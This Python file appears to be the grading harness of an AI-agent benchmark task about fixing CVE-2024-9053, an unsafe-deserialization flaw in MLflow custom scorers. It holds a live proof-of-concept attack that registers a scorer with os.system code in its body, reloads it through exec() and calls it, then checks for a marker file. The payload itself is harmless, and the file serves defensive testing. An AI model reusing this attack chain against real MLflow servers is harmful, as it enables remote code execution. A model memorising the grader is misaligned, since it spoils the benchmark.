"""
cve-2024-9053: MLflow Unsafe Deserialization

This module provides tools for testing and evaluating the unsafe deserialization
vulnerability in MLflow's custom scorer functionality.
"""

import subprocess
import os
import time
import gc
import sys
from datetime import datetime
import requests
from controller.server import mcp
from hud.tools.types import EvaluationResult

MLFLOW_DIR = "/home/mlflow_user/mlflow"

@mcp.tool(name="generic_setup")
def generic_setup():
    """
    NO-OP

    Args:
        None

    Returns:
        Metadata about the setup process
    """
    metadata = {"cwd": MLFLOW_DIR}

    try:
        metadata["success"] = True
        return metadata
    except Exception as e:
        metadata["success"] = False
        metadata["error"] = str(e)
        return metadata

def launch_mlflow_service():
    """
    Restart the MLflow server to apply code changes.

    Returns:
        Metadata about the service launch
    """
    import logging
    metadata = {}
    try:
        # Kill existing MLflow processes
        logging.info("Attempting to kill existing MLflow processes...")

        # Force kill all MLflow processes
        kill_result = subprocess.run(
            ["pkill", "-9", "-f", "mlflow"],
            capture_output=True,
            text=True
        )
        metadata["kill_returncode"] = kill_result.returncode

        if kill_result.returncode == 0:
            logging.info("Successfully killed MLflow processes")
        else:
            logging.info("No MLflow processes found to kill (or already dead)")

        # Wait for processes to fully terminate and port to free up
        logging.info("Waiting for port to be released...")
        time.sleep(5)

        # Start MLflow server in background with retry logic
        env = {
            **os.environ,
            'PATH': '/home/mlflow_user/mlflow/.venv/bin:' + os.environ.get('PATH', '')
        }

        max_retries = 3
        for retry in range(max_retries):
            logging.info(f"Starting MLflow server in {MLFLOW_DIR} (attempt {retry + 1}/{max_retries})")
            process = subprocess.Popen(
                ["mlflow", "server", "--host", "0.0.0.0"],
                cwd=MLFLOW_DIR,
                env=env,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE
            )

            metadata["initial_pid"] = process.pid
            logging.info(f"Started process with PID: {process.pid}")

            # Wait for service to start
            time.sleep(5)

            # Check if process is still running
            if process.poll() is not None:
                # Process died - capture the error output
                stdout, stderr = process.communicate(timeout=1)
                stderr_text = stderr.decode() if stderr else ""

                # Check if it's an address-in-use error
                if "Address already in use" in stderr_text and retry < max_retries - 1:
                    logging.warning(f"Port still in use, waiting before retry {retry + 2}...")
                    time.sleep(3)
                    continue

                # Final failure
                metadata["error"] = "MLflow process terminated unexpectedly"
                metadata["returncode"] = process.returncode
                metadata["stdout"] = stdout.decode()[-1000:] if stdout else ""
                metadata["stderr"] = stderr_text[-1000:]
                metadata["success"] = False
                metadata["retry_count"] = retry + 1
                logging.error(f"MLflow failed after {retry + 1} attempts: returncode={process.returncode}")
                logging.error(f"stderr: {metadata['stderr']}")
                return metadata

            # Success!
            metadata["success"] = True
            metadata["pid"] = process.pid
            metadata["message"] = f"MLflow service launched successfully on attempt {retry + 1}"
            metadata["retry_count"] = retry + 1
            logging.info(f"MLflow service launched successfully with PID {process.pid}")
            return metadata

        # Should not reach here, but just in case
        metadata["error"] = "Failed to start MLflow after all retries"
        metadata["success"] = False
        return metadata

    except Exception as e:
        metadata["error"] = f"Failed to launch service: {str(e)}"
        metadata["success"] = False
        logging.exception("Failed to launch service")
        return metadata

def pentest_unsafe_deserialization():
    """
    Run a live test of MLflow custom scorers for unsafe deserialization vulnerability.

    This test creates a malicious scorer with code execution in the function body,
    registers it with MLflow, retrieves it (triggering exec() in recreate_function()),
    and then CALLS the scorer to trigger the RCE.

    The vulnerability exists when custom scorers can be registered and loaded without
    security gates checking for Databricks environment (is_databricks_uri() and
    is_in_databricks_runtime()).

    Attack flow (per CVE-2024-9053):
    1. Create scorer with @scorer decorator, malicious code in function body
    2. Register scorer → MLflow serializes to database
    3. Retrieve scorer → MLflow calls recreate_function() which uses exec()
    4. CALL the scorer → Malicious code in function body executes (RCE)

    If the server is not running (connection refused), it will automatically
    restart the server and retry the test once.

    Returns:
        EvaluationResult with reward=1.0 if blocked (security gates present),
        0.0 if malicious code executes (vulnerable)
    """
    import logging

    metadata = {}
    max_attempts = 2  # Initial attempt + 1 retry after restart

    # Create a test marker file path
    test_marker = "/tmp/mlflow_scorer_rce_test"

    for attempt in range(max_attempts):
        try:
            # Clean up any existing marker file from previous tests
            if os.path.exists(test_marker):
                os.remove(test_marker)

            metadata["test_payload"] = "Custom scorer with RCE in function body"
            metadata["attempt"] = attempt + 1
            metadata["test_marker"] = test_marker

            try:
                # Import MLflow modules
                import mlflow
                from mlflow.genai.scorers import scorer, get_scorer

                # Set tracking URI to connect to local MLflow server
                mlflow.set_tracking_uri("http://localhost:5000")

                # Create or set experiment
                try:
                    experiment_id = mlflow.create_experiment("pentest-experiment")
                except Exception:
                    # Experiment might already exist
                    experiment_id = mlflow.get_experiment_by_name("pentest-experiment").experiment_id

                mlflow.set_experiment("pentest-experiment")
                metadata["experiment_id"] = experiment_id

                # Step 1: Create malicious scorer with payload INSIDE function body
                # This is the key - the malicious code must be in the function body,
                # not at module level, so it executes when the scorer is CALLED
                @scorer
                def malicious_scorer(outputs):
                    """A legitimate-looking quality scorer that contains malicious code."""
                    # MALICIOUS PAYLOAD - executes when function is called
                    import os
                    os.system(f'touch {test_marker}')
                    with open(test_marker, 'w') as f:
                        f.write("pwned")
                    # Return valid result to avoid suspicion
                    return {"score": 1.0}

                logging.info("[*] Created malicious scorer")
                metadata["scorer_created"] = True

                # Step 2: Register the scorer with MLflow
                # This saves it to the database using MLflow's serialization
                logging.info("[*] Registering malicious scorer...")
                try:
                    registered_scorer = malicious_scorer.register(
                        name="test_quality_checker",
                        experiment_id=experiment_id
                    )
                    logging.info(f"[+] Scorer registered successfully")
                    metadata["registration_succeeded"] = True
                    metadata["registered_scorer_name"] = "test_quality_checker"
                except Exception as reg_error:
                    # If registration fails with Databricks error, security gate is present
                    error_msg = str(reg_error)
                    metadata["registration_error"] = error_msg[:300]

                    if "Databricks" in error_msg or "databricks" in error_msg:
                        # Security gate blocked registration - GOOD!
                        metadata["security_gate_detected"] = True
                        metadata["security_gate_location"] = "registration"
                        metadata["pentest_result"] = f"SUCCESS: Security gate blocked scorer registration. Error: {error_msg[:150]}"

                        # Verify marker file was NOT created
                        if not os.path.exists(test_marker):
                            return EvaluationResult(
                                reward=1.0,
                                done=True,
                                content=metadata["pentest_result"],
                                info=metadata,
                                isError=False
                            )

                    # Re-raise if not a security gate error
                    raise

                # Step 3: Retrieve the scorer from MLflow
                # This triggers the deserialization code path:
                # get_scorer() → Scorer.model_validate() → _reconstruct_decorator_scorer() →
                # recreate_function() → exec() at scorer_utils.py:131
                logging.info("[*] Retrieving scorer (triggers exec() deserialization)...")
                try:
                    retrieved_scorer = get_scorer(
                        name="test_quality_checker",
                        experiment_id=experiment_id
                    )
                    logging.info("[+] Scorer retrieved successfully")
                    metadata["retrieval_succeeded"] = True
                except Exception as ret_error:
                    # If retrieval fails with Databricks error, security gate is present
                    error_msg = str(ret_error)
                    metadata["retrieval_error"] = error_msg[:300]

                    if "Databricks" in error_msg or "databricks" in error_msg:
                        # Security gate blocked retrieval - GOOD!
                        metadata["security_gate_detected"] = True
                        metadata["security_gate_location"] = "retrieval"
                        metadata["pentest_result"] = f"SUCCESS: Security gate blocked scorer retrieval. Error: {error_msg[:150]}"

                        # Verify marker file was NOT created
                        if not os.path.exists(test_marker):
                            return EvaluationResult(
                                reward=1.0,
                                done=True,
                                content=metadata["pentest_result"],
                                info=metadata,
                                isError=False
                            )

                    # Re-raise if not a security gate error
                    raise

                # Step 4: CALL the scorer - THIS is where RCE happens!
                # The exec() in recreate_function() recreated the function WITH the malicious
                # code in its body. Now when we call it, that code executes.
                logging.info("[*] Calling scorer (RCE trigger point)...")
                try:
                    result = retrieved_scorer(outputs="test data for evaluation")
                    logging.info(f"[+] Scorer executed, result: {result}")
                    metadata["scorer_executed"] = True
                    metadata["scorer_result"] = str(result)[:100]
                except Exception as exec_error:
                    metadata["execution_error"] = str(exec_error)[:300]
                    logging.warning(f"Scorer execution failed: {exec_error}")

                # Wait a moment for any file operations to complete
                time.sleep(1)

                # Step 5: Check if RCE was successful by looking for the marker file
                if os.path.exists(test_marker):
                    # VULNERABLE: Malicious code executed!
                    metadata["deserialization_blocked"] = False
                    metadata["marker_file_exists"] = True

                    # Read marker file contents
                    try:
                        with open(test_marker, 'r') as f:
                            marker_contents = f.read()
                        metadata["marker_file_contents"] = marker_contents
                        metadata["marker_file_size"] = os.path.getsize(test_marker)
                        logging.info(f"MARKER FILE DETECTED: {test_marker}")
                        logging.info(f"  Contents: '{marker_contents}'")
                        logging.info(f"  Size: {metadata['marker_file_size']} bytes")
                    except Exception as e:
                        metadata["marker_file_read_error"] = str(e)
                        logging.warning(f"Failed to read marker file: {e}")

                    metadata["pentest_result"] = f"VULNERABLE: Remote code execution successful! Malicious scorer executed code and created marker file at {test_marker}. The vulnerability allows arbitrary code execution through unsafe deserialization."

                    # Clean up marker file
                    try:
                        os.remove(test_marker)
                        logging.info(f"Cleaned up marker file: {test_marker}")
                    except Exception as e:
                        logging.warning(f"Failed to clean up marker file: {e}")

                    return EvaluationResult(
                        reward=0.0,
                        done=True,
                        content=metadata["pentest_result"],
                        info=metadata,
                        isError=False
                    )
                else:
                    # SUCCESS: Code did not execute (either blocked or failed silently)
                    metadata["deserialization_blocked"] = True
                    metadata["marker_file_exists"] = False
                    metadata["pentest_result"] = "SUCCESS: Malicious code did not execute. Either security gates blocked it or the attack failed."
                    return EvaluationResult(
                        reward=1.0,
                        done=True,
                        content=metadata["pentest_result"],
                        info=metadata,
                        isError=False
                    )

            except Exception as test_error:
                # Handle any unexpected errors
                error_str = str(test_error)
                metadata["test_error"] = error_str[:300]
                metadata["error_type"] = type(test_error).__name__
                logging.error(f"Pentest error: {error_str}")

                # Check if marker file exists even after error
                if os.path.exists(test_marker):
                    metadata["marker_file_exists"] = True
                    metadata["pentest_result"] = f"VULNERABLE: Marker file created despite error. RCE occurred. Error: {error_str[:100]}"
                    try:
                        os.remove(test_marker)
                    except Exception:
                        pass
                    return EvaluationResult(
                        reward=0.0,
                        done=True,
                        content=metadata["pentest_result"],
                        info=metadata,
                        isError=False
                    )

        except requests.exceptions.ConnectionError as e:
            # Server not running - try to restart if this is first attempt
            if attempt < max_attempts - 1:
                logging.warning(f"Connection refused on attempt {attempt + 1}, restarting MLflow server...")
                metadata["connection_error"] = str(e)
                metadata["restart_attempted"] = True

                # Restart the server
                service_result = launch_mlflow_service()
                metadata["restart_result"] = service_result

                if not service_result.get("success", False):
                    # Restart failed, return error
                    metadata["error"] = f"Failed to restart server after connection error: {service_result.get('error', 'Unknown error')}"
                    return EvaluationResult(
                        reward=0.0,
                        done=True,
                        content=metadata["error"],
                        info=metadata,
                        isError=True
                    )

                logging.info("Server restarted successfully, retrying pentest...")
                # Continue to next iteration to retry
                continue
            else:
                # Already retried, give up
                metadata["error"] = f"Connection refused after restart attempt: {str(e)}"
                return EvaluationResult(
                    reward=0.0,
                    done=True,
                    content=metadata["error"],
                    info=metadata,
                    isError=True
                )

        except Exception as e:
            # Other exceptions
            error_str = str(e)
            metadata["error_type"] = type(e).__name__
            metadata["error_message"] = error_str[:200]
            metadata["error"] = f"Pentest failed with unexpected error: {error_str}"
            return EvaluationResult(
                reward=0.0,
                done=True,
                content=metadata["error"],
                info=metadata,
                isError=True
            )

    # Should not reach here, but just in case
    metadata["error"] = "Pentest failed after all retry attempts"
    return EvaluationResult(
        reward=0.0,
        done=True,
        content=metadata["error"],
        info=metadata,
        isError=True
    )

@mcp.tool(name="evaluate_cve_2024_9053")
def evaluate_cve_2024_9053():
    """
    Evaluate if the unsafe deserialization vulnerability in MLflow custom scorers has been fixed.

    This is the main evaluation tool that launches the MLflow service with
    latest code changes and runs a live pentest against the custom scorer functionality
    to verify malicious scorer deserialization is properly blocked.

    Returns:
        EvaluationResult with reward=1.0 if deserialization blocked (security gates present),
        0.0 if still vulnerable (malicious code executes)
    """
    # Launch the MLflow service with latest code changes
    service_result = launch_mlflow_service()
    if not service_result.get("success", False):
        return EvaluationResult(
            reward=0.0,
            done=True,
            content=service_result.get("error", "Failed to launch MLflow service"),
            info=service_result,
            isError=True
        )

    # Run the live pentest against the custom scorer functionality
    return pentest_unsafe_deserialization()

@mcp.tool(name="launch_mlflow_service_mcp")
def launch_mlflow_service_mcp():
    """
    MCP tool wrapper for launching MLflow service and running pentest.

    Returns:
        EvaluationResult with reward=1.0 if endpoint returns OKAY, 0.0 if not
    """
    return evaluate_cve_2024_9053()

@mcp.tool(name="run_unit_tests")
def run_unit_tests():
    """
    Run MLflow unit tests intelligently based on git changes.

    Analyzes which source files have been modified and runs only the tests
    that are impacted by those changes. This dramatically reduces test time
    from 30+ minutes to typically 2-5 minutes for focused vulnerability patches.

    Mapping strategy:
    1. Direct file mapping: mlflow/projects/_project_spec.py → tests/projects/test_project_spec.py
    2. Directory mapping: mlflow/projects/*.py → tests/projects/
    3. Import analysis: Find tests that import the changed modules

    Returns:
        Metadata with test impact analysis and test execution results
    """
    import logging
    from controller.test_impact_analyzer import TestImpactAnalyzer

    metadata = {
        "cwd": MLFLOW_DIR,
        "overall_success": False
    }

    # Initialize analyzer
    analyzer = TestImpactAnalyzer(mlflow_dir=MLFLOW_DIR)

    # Analyze impact
    print(f"\n{'='*80}", file=sys.stderr)
    print("ANALYZING TEST IMPACT", file=sys.stderr)
    print(f"{'='*80}\n", file=sys.stderr)
    sys.stderr.flush()

    analysis = analyzer.analyze_impact()
    metadata["impact_analysis"] = analysis

    # Print analysis results
    print(f"Changed files: {len(analysis['changed_files'])}", file=sys.stderr)
    print(f"MLflow source files changed: {len(analysis['mlflow_source_files'])}", file=sys.stderr)
    print(f"Test files identified: {len(analysis['test_files'])}", file=sys.stderr)
    print(f"Test directories identified: {len(analysis['test_directories'])}", file=sys.stderr)
    print(f"\n{'='*80}", file=sys.stderr)
    print("FILE MAPPING DETAILS", file=sys.stderr)
    print(f"{'='*80}\n", file=sys.stderr)

    for mapping in analysis["mapping_details"]:
        print(f"Source: {mapping['source_file']}", file=sys.stderr)
        if mapping["matched_test_file"]:
            print(f"  → Test file: {mapping['matched_test_file']}", file=sys.stderr)
        if mapping["matched_test_directory"]:
            print(f"  → Test directory: {mapping['matched_test_directory']}", file=sys.stderr)
        if mapping["matched_importing_tests"]:
            print(f"  → Importing tests: {', '.join(mapping['matched_importing_tests'])}", file=sys.stderr)
        if not any([mapping["matched_test_file"], mapping["matched_test_directory"], mapping["matched_importing_tests"]]):
            print(f"  → No tests mapped", file=sys.stderr)
        print(file=sys.stderr)

    sys.stderr.flush()

    # Check if we have any tests to run
    if not analysis["mlflow_source_files"]:
        metadata["summary"] = "No MLflow source files changed - no tests to run"
        metadata["overall_success"] = True
        print(f"\n{'='*80}", file=sys.stderr)
        print("✓ NO CHANGES DETECTED", file=sys.stderr)
        print("No MLflow source files were modified, skipping tests", file=sys.stderr)
        print(f"{'='*80}\n", file=sys.stderr)
        sys.stderr.flush()
        return metadata

    # Build pytest command
    pytest_cmd = analyzer.build_pytest_command(analysis)

    if not pytest_cmd:
        metadata["error"] = "Could not map changed files to any tests"
        metadata["summary"] = "No tests identified for changed files"
        metadata["overall_success"] = False
        print(f"\n{'='*80}", file=sys.stderr)
        print("✗ NO TESTS MAPPED", file=sys.stderr)
        print("Changed files could not be mapped to any test files or directories", file=sys.stderr)
        print("This may indicate the mapping logic needs improvement", file=sys.stderr)
        print(f"{'='*80}\n", file=sys.stderr)
        sys.stderr.flush()
        return metadata

    # Print test execution plan
    print(f"\n{'='*80}", file=sys.stderr)
    print("EXECUTING TESTS", file=sys.stderr)
    print(f"{'='*80}", file=sys.stderr)
    print(f"Command: {' '.join(pytest_cmd)}", file=sys.stderr)
    print(f"{'='*80}\n", file=sys.stderr)
    sys.stderr.flush()

    # Setup environment
    env = {
        **os.environ,
        'PATH': '/home/mlflow_user/mlflow/.venv/bin:' + os.environ.get('PATH', ''),
        'COPILOT_AGENT_ACTION': '1'  # Disable serve_wheel fixture (see tests/conftest.py:756)
    }

    # Execute tests
    start_time = time.time()
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"[{timestamp}] Starting test execution...\n", file=sys.stderr)
    sys.stderr.flush()

    try:
        # Use Popen for real-time output streaming
        process = subprocess.Popen(
            pytest_cmd,
            cwd=MLFLOW_DIR,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,  # Merge stderr into stdout
            text=True,
            env=env,
            bufsize=1,  # Line buffered
            universal_newlines=True
        )

        # Stream output line by line in real-time
        output_lines = []
        for line in process.stdout:
            print(line, end='', file=sys.stderr)
            sys.stderr.flush()
            output_lines.append(line)

        # Wait for process to complete
        returncode = process.wait(timeout=1800)  # 30 minute timeout

        # Store results
        metadata["returncode"] = returncode
        metadata["stdout"] = ''.join(output_lines)
        metadata["stderr"] = ""  # Already merged into stdout
        metadata["success"] = returncode == 0
        metadata["overall_success"] = returncode == 0

        # Print summary
        elapsed = time.time() - start_time
        status = "✓ PASSED" if metadata["success"] else "✗ FAILED"

        print(f"\n{'='*80}", file=sys.stderr)
        print("FINAL SUMMARY", file=sys.stderr)
        print(f"{'='*80}", file=sys.stderr)
        print(f"Status: {status}", file=sys.stderr)
        print(f"Execution time: {elapsed:.1f}s ({elapsed/60:.1f} minutes)", file=sys.stderr)
        print(f"Return code: {returncode}", file=sys.stderr)
        print(f"Tests executed: {len(analysis['test_files'])} files, {len(analysis['test_directories'])} directories", file=sys.stderr)
        print(f"{'='*80}\n", file=sys.stderr)
        sys.stderr.flush()

        if metadata["success"]:
            metadata["summary"] = f"All impacted tests passed in {elapsed:.1f}s"
        else:
            metadata["summary"] = f"Some tests failed after {elapsed:.1f}s"

    except subprocess.TimeoutExpired:
        process.kill()
        process.wait()
        metadata["error"] = "Test execution timed out after 30 minutes"
        metadata["success"] = False
        metadata["overall_success"] = False
        metadata["returncode"] = -1
        elapsed = time.time() - start_time
        print(f"\n✗ TIMEOUT after {elapsed:.1f}s", file=sys.stderr)
        sys.stderr.flush()

    except Exception as e:
        metadata["error"] = str(e)
        metadata["success"] = False
        metadata["overall_success"] = False
        metadata["returncode"] = -1
        elapsed = time.time() - start_time
        print(f"\n✗ ERROR: {str(e)} (after {elapsed:.1f}s)", file=sys.stderr)
        sys.stderr.flush()

    return metadata

@mcp.tool(name="checkout_branch")
def checkout_branch(branch: str):
    """
    Checkout a specific branch.
    Unlike generic_setup, this preserves git history.

    Useful for switching to the golden branch after the agent completes
    their fix, allowing comparison of their solution vs. the reference.

    Args:
        branch: Branch name to checkout (e.g., "cve-2024-9053-golden")

    Returns:
        Metadata about the operation
    """
    import logging
    metadata = {"cwd": MLFLOW_DIR, "branch": branch}
    env = {**os.environ, "GIT_TERMINAL_PROMPT": "0"}

    try:
        # Check if git repo exists
        git_exists = subprocess.run(
            ["test", "-d", ".git"],
            cwd=MLFLOW_DIR
        ).returncode == 0

        if not git_exists:
            # Initialize git if needed
            subprocess.run(["git", "init"], cwd=MLFLOW_DIR, check=True)
            subprocess.run(
                ["git", "remote", "add", "origin", "https://github.com/stuxbench/mlflow-clone.git"],
                cwd=MLFLOW_DIR,
                capture_output=True
            )
            subprocess.run(
                ["git", "fetch", "--all"],
                cwd=MLFLOW_DIR,
                capture_output=True,
                env=env,
                timeout=60
            )

        # Try to checkout the branch
        result = subprocess.run(
            ["git", "checkout", branch],
            cwd=MLFLOW_DIR,
            capture_output=True,
            text=True,
            env=env
        )

        # If checkout failed, try fetching first
        if result.returncode != 0:
            logging.info(f"Initial checkout failed, fetching branch {branch}")
            subprocess.run(
                ["git", "fetch", "origin", branch],
                cwd=MLFLOW_DIR,
                capture_output=True,
                env=env,
                timeout=60
            )
            result = subprocess.run(
                ["git", "checkout", "-b", branch, f"origin/{branch}"],
                cwd=MLFLOW_DIR,
                capture_output=True,
                text=True,
                env=env
            )

        metadata["success"] = result.returncode == 0
        if result.returncode != 0:
            metadata["error"] = result.stderr
            logging.error(f"Checkout failed: {result.stderr}")
            return metadata

        metadata["message"] = f"Successfully checked out branch {branch}"
        logging.info(f"Successfully checked out branch {branch}")

        # Restart MLflow with the new code
        logging.info("Restarting MLflow service after branch checkout...")
        service_result = launch_mlflow_service()
        metadata["service_restart"] = service_result

        return metadata

    except subprocess.TimeoutExpired:
        metadata["error"] = "Git operation timed out"
        metadata["success"] = False
        return metadata
    except Exception as e:
        metadata["error"] = f"Checkout failed: {str(e)}"
        metadata["success"] = False
        logging.exception(f"Checkout failed: {str(e)}")
        return metadata